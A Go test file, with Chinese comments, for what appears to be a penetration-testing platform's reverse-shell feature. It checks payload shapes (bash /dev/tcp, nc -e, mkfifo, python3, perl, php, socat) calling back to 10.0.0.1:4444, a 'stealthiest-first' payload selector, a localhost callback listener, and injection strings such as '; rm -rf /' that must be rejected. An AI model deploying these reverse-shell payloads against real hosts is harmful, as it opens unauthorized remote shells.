package server

import (
	"net"
	"strconv"
	"strings"
	"testing"
	"time"
)

// freePort 找一个当前可用的 TCP 端口。反弹 shell 的监听端口必须是确定值
// （目标要知道往哪连），所以 start 拒绝 0；测试改用这里探到的端口。
func freePort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("探测可用端口失败: %v", err)
	}
	defer ln.Close()
	return ln.Addr().(*net.TCPAddr).Port
}

// TestBuildReverseShellCommandShapes 每种载荷都要真的把回连地址和端口写进去，
// 且语法符合该工具的用法。
func TestBuildReverseShellCommandShapes(t *testing.T) {
	cases := []struct {
		kind  ReverseShellKind
		wants []string
	}{
		{ReverseShellBashDevTCP, []string{"bash", "/dev/tcp/10.0.0.1/4444"}},
		{ReverseShellNcE, []string{"nc 10.0.0.1 4444", "-e /bin/sh"}},
		{ReverseShellNcFifo, []string{"mkfifo", "nc 10.0.0.1 4444", "/bin/sh -i"}},
		{ReverseShellPython3, []string{"python3 -c", "socket", `"10.0.0.1"`, "4444", "pty.spawn"}},
		{ReverseShellPerl, []string{"perl -e", "Socket", "10.0.0.1", "4444"}},
		{ReverseShellPHP, []string{"php -r", "fsockopen", "10.0.0.1", "4444"}},
		{ReverseShellSocat, []string{"socat", "EXEC", "TCP:10.0.0.1:4444"}},
	}
	for _, tc := range cases {
		t.Run(string(tc.kind), func(t *testing.T) {
			cmd, err := buildReverseShellCommand(tc.kind, "10.0.0.1", 4444)
			if err != nil {
				t.Fatalf("buildReverseShellCommand(%s) 报错: %v", tc.kind, err)
			}
			for _, want := range tc.wants {
				if !strings.Contains(cmd, want) {
					t.Errorf("载荷缺少 %q\n实际: %s", want, cmd)
				}
			}
		})
	}
}

// TestBuildReverseShellCommandRejectsBadInput 回连地址会被拼进 shell 命令，
// 非法输入必须直接拒绝，而不是拼出一条会被注入的命令。
func TestBuildReverseShellCommandRejectsBadInput(t *testing.T) {
	badHosts := []string{
		"",
		"10.0.0.1; rm -rf /",
		"10.0.0.1 && id",
		"10.0.0.1|id",
		"$(id)",
		"`id`",
		"10.0.0.1\nid",
		"10.0.0.1 'x'",
		"10.0.0.1>/tmp/x",
	}
	for _, h := range badHosts {
		t.Run("host="+h, func(t *testing.T) {
			for _, kind := range reverseShellKinds {
				cmd, err := buildReverseShellCommand(kind, h, 4444)
				if err == nil {
					t.Errorf("地址 %q 应被拒绝，却生成了命令: %s", h, cmd)
				}
				if cmd != "" {
					t.Errorf("地址 %q 被拒绝时不应返回命令，实际: %s", h, cmd)
				}
			}
		})
	}

	for _, port := range []int{0, -1, 65536, 99999} {
		if _, err := buildReverseShellCommand(ReverseShellNcE, "10.0.0.1", port); err == nil {
			t.Errorf("端口 %d 应被拒绝", port)
		}
	}

	if _, err := buildReverseShellCommand("nonexistent", "10.0.0.1", 4444); err == nil {
		t.Error("未知类型应被拒绝")
	}
}

// TestBuildReverseShellCommandIPv6 IPv6 字面量在 shell 里必须加方括号，
// 否则 nc/socat 会把冒号当成端口分隔符。
func TestBuildReverseShellCommandIPv6(t *testing.T) {
	cmd, err := buildReverseShellCommand(ReverseShellNcE, "fd00::1", 4444)
	if err != nil {
		t.Fatalf("IPv6 地址应被接受: %v", err)
	}
	if !strings.Contains(cmd, "[fd00::1]") {
		t.Errorf("IPv6 地址未加方括号\n实际: %s", cmd)
	}
}

// TestSelectReverseShellKindPicksStealthiest 选型要按隐蔽性优先级走，
// 有 socat/bash 时不能退到 nc。
func TestSelectReverseShellKindPicksStealthiest(t *testing.T) {
	cases := []struct {
		name string
		bins []string
		want ReverseShellKind
	}{
		{"socat 优先", []string{"nc", "bash", "socat", "python3"}, ReverseShellSocat},
		{"bash 次之", []string{"nc", "bash", "python3"}, ReverseShellBashDevTCP},
		{"python3", []string{"nc", "python3", "perl"}, ReverseShellPython3},
		{"perl", []string{"nc", "perl"}, ReverseShellPerl},
		{"nc", []string{"nc"}, ReverseShellNcE},
		{"ncat 视同 nc", []string{"ncat"}, ReverseShellNcE},
		{"busybox", []string{"busybox"}, ReverseShellNcFifo},
		{"php", []string{"php"}, ReverseShellPHP},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, why, ok := selectReverseShellKind(tc.bins)
			if !ok {
				t.Fatalf("bins=%v 应能选型，why=%s", tc.bins, why)
			}
			if got != tc.want {
				t.Errorf("selectReverseShellKind(%v) = %s, want %s", tc.bins, got, tc.want)
			}
			if why == "" {
				t.Error("必须给出选型理由（审计要能复盘）")
			}
		})
	}
}

// TestSelectReverseShellKindNoTools 目标什么都没有时必须明确说不行，不能瞎给一个载荷。
func TestSelectReverseShellKindNoTools(t *testing.T) {
	kind, why, ok := selectReverseShellKind([]string{"curl", "wget"})
	if ok {
		t.Errorf("无可用工具时不应选型，却得到 %s", kind)
	}
	if kind != "" {
		t.Errorf("无可用工具时应返回空类型，实际 %s", kind)
	}
	if why == "" {
		t.Error("必须说明为什么不行")
	}
}

// TestReverseShellListenerLifecycle 监听器要能起、能收连接、能写命令、能关。
func TestReverseShellListenerLifecycle(t *testing.T) {
	l, err := reverseShells.start("127.0.0.1", freePort(t), "test")
	if err != nil {
		t.Fatalf("启动监听器失败: %v", err)
	}
	defer reverseShells.remove(l.ID)

	port := l.ln.Addr().(*net.TCPAddr).Port
	if port <= 0 {
		t.Fatalf("未拿到监听端口: %v", l.ln.Addr())
	}

	// 还没连上时读写都应明确报错，而不是 panic 或静默成功。
	if err := l.Write("id"); err == nil {
		t.Error("未连接时 Write 应报错")
	}
	if _, err := l.ReadNonBlocking(1024); err == nil {
		t.Error("未连接时 Read 应报错")
	}

	snap := l.snapshot()
	if snap.Status != "listening" {
		t.Errorf("初始状态 = %s, want listening", snap.Status)
	}
	if snap.ConnectedAt != nil {
		t.Error("未连接时 ConnectedAt 应为 nil")
	}

	// 目标侧回连。
	done := make(chan error, 1)
	go func() {
		c, derr := net.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)))
		if derr != nil {
			done <- derr
			return
		}
		defer c.Close()
		_, _ = c.Write([]byte("hello-from-target\n"))
		done <- nil
	}()
	if err := <-done; err != nil {
		t.Fatalf("目标回连失败: %v", err)
	}

	// 等连接被接受。
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if l.snapshot().Status == "connected" {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	snap = l.snapshot()
	if snap.Status != "connected" {
		t.Fatalf("回连后状态 = %s, want connected", snap.Status)
	}
	if snap.Peer == "" {
		t.Error("回连后应记录对端地址")
	}

	// 读出目标发来的数据。
	var got []byte
	for time.Now().Before(deadline) && len(got) == 0 {
		b, rerr := l.ReadNonBlocking(1024)
		if rerr == nil && len(b) > 0 {
			got = b
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if !strings.Contains(string(got), "hello-from-target") {
		t.Errorf("未读到目标数据，实际: %q", string(got))
	}

	// 写命令必须自动补换行，否则目标 shell 不会执行。
	if err := l.Write("id"); err != nil {
		t.Errorf("Write 失败: %v", err)
	}

	// 关闭后再操作应报错。
	if err := l.Close(); err != nil {
		t.Errorf("Close 失败: %v", err)
	}
	if err := l.Write("id"); err == nil {
		t.Error("关闭后 Write 应报错")
	}
	// 重复关闭应幂等。
	if err := l.Close(); err != nil {
		t.Errorf("重复 Close 应幂等，实际: %v", err)
	}
}

// TestReverseShellListenerRejectsBadPort 非法端口必须在起监听前就拒绝。
func TestReverseShellListenerRejectsBadPort(t *testing.T) {
	for _, p := range []int{0, -1, 65536} {
		if _, err := reverseShells.start("127.0.0.1", p, "test"); err == nil {
			t.Errorf("端口 %d 应被拒绝", p)
		}
	}
}

// TestReverseShellListenerNewConnectionReplacesOld 新连接应顶掉旧连接，
// 避免平台侧堆积一串半死连接。
func TestReverseShellListenerNewConnectionReplacesOld(t *testing.T) {
	l, err := reverseShells.start("127.0.0.1", freePort(t), "test")
	if err != nil {
		t.Fatalf("启动失败: %v", err)
	}
	defer reverseShells.remove(l.ID)
	port := l.ln.Addr().(*net.TCPAddr).Port

	c1, err := net.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)))
	if err != nil {
		t.Fatalf("第一次回连失败: %v", err)
	}
	defer c1.Close()
	waitConnected(t, l)

	c2, err := net.Dial("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port)))
	if err != nil {
		t.Fatalf("第二次回连失败: %v", err)
	}
	defer c2.Close()

	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if l.snapshot().Peer != "" && !strings.HasPrefix(l.snapshot().Peer, "127.0.0.1") {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	// 旧连接应已被关闭：向它写数据应失败。
	_ = c1.SetWriteDeadline(time.Now().Add(500 * time.Millisecond))
	if _, err := c1.Write([]byte("x")); err == nil {
		// 有些平台关闭后首次写仍成功，第二次才报错，再试一次。
		time.Sleep(100 * time.Millisecond)
		_ = c1.SetWriteDeadline(time.Now().Add(500 * time.Millisecond))
		if _, err2 := c1.Write([]byte("y")); err2 == nil {
			t.Error("旧连接应已被顶掉，写入却仍然成功")
		}
	}
}

func waitConnected(t *testing.T, l *ReverseShellListener) {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		if l.snapshot().Status == "connected" {
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
	t.Fatal("等待目标回连超时")
}

// TestReverseShellRegistryListAndRemove 注册表要能列出和移除监听器。
func TestReverseShellRegistryListAndRemove(t *testing.T) {
	before := len(reverseShells.list())
	l, err := reverseShells.start("127.0.0.1", freePort(t), "test")
	if err != nil {
		t.Fatalf("启动失败: %v", err)
	}
	if len(reverseShells.list()) != before+1 {
		t.Error("list 应包含新监听器")
	}
	if _, ok := reverseShells.get(l.ID); !ok {
		t.Error("get 应能取到监听器")
	}
	if !reverseShells.remove(l.ID) {
		t.Error("remove 应返回 true")
	}
	if _, ok := reverseShells.get(l.ID); ok {
		t.Error("remove 后 get 不应再取到")
	}
	if reverseShells.remove(l.ID) {
		t.Error("重复 remove 应返回 false")
	}
}

// TestReverseShellTokenIsRandom 标记不能是固定值，否则同一主机多次投递会撞。
func TestReverseShellTokenIsRandom(t *testing.T) {
	seen := map[string]bool{}
	for i := 0; i < 20; i++ {
		tok := reverseShellToken()
		if tok == "" {
			t.Fatal("token 不应为空")
		}
		if seen[tok] {
			t.Fatalf("token %q 重复出现", tok)
		}
		seen[tok] = true
	}
}

// TestBuildReverseShellCommandPortIsNumeric 端口必须以十进制出现，不能被
// 拼成字符串后被 shell 当成别的东西。
func TestBuildReverseShellCommandPortIsNumeric(t *testing.T) {
	cmd, err := buildReverseShellCommand(ReverseShellNcE, "10.0.0.1", 4444)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(cmd, " "+strconv.Itoa(4444)) {
		t.Errorf("端口未以十进制出现\n实际: %s", cmd)
	}
}
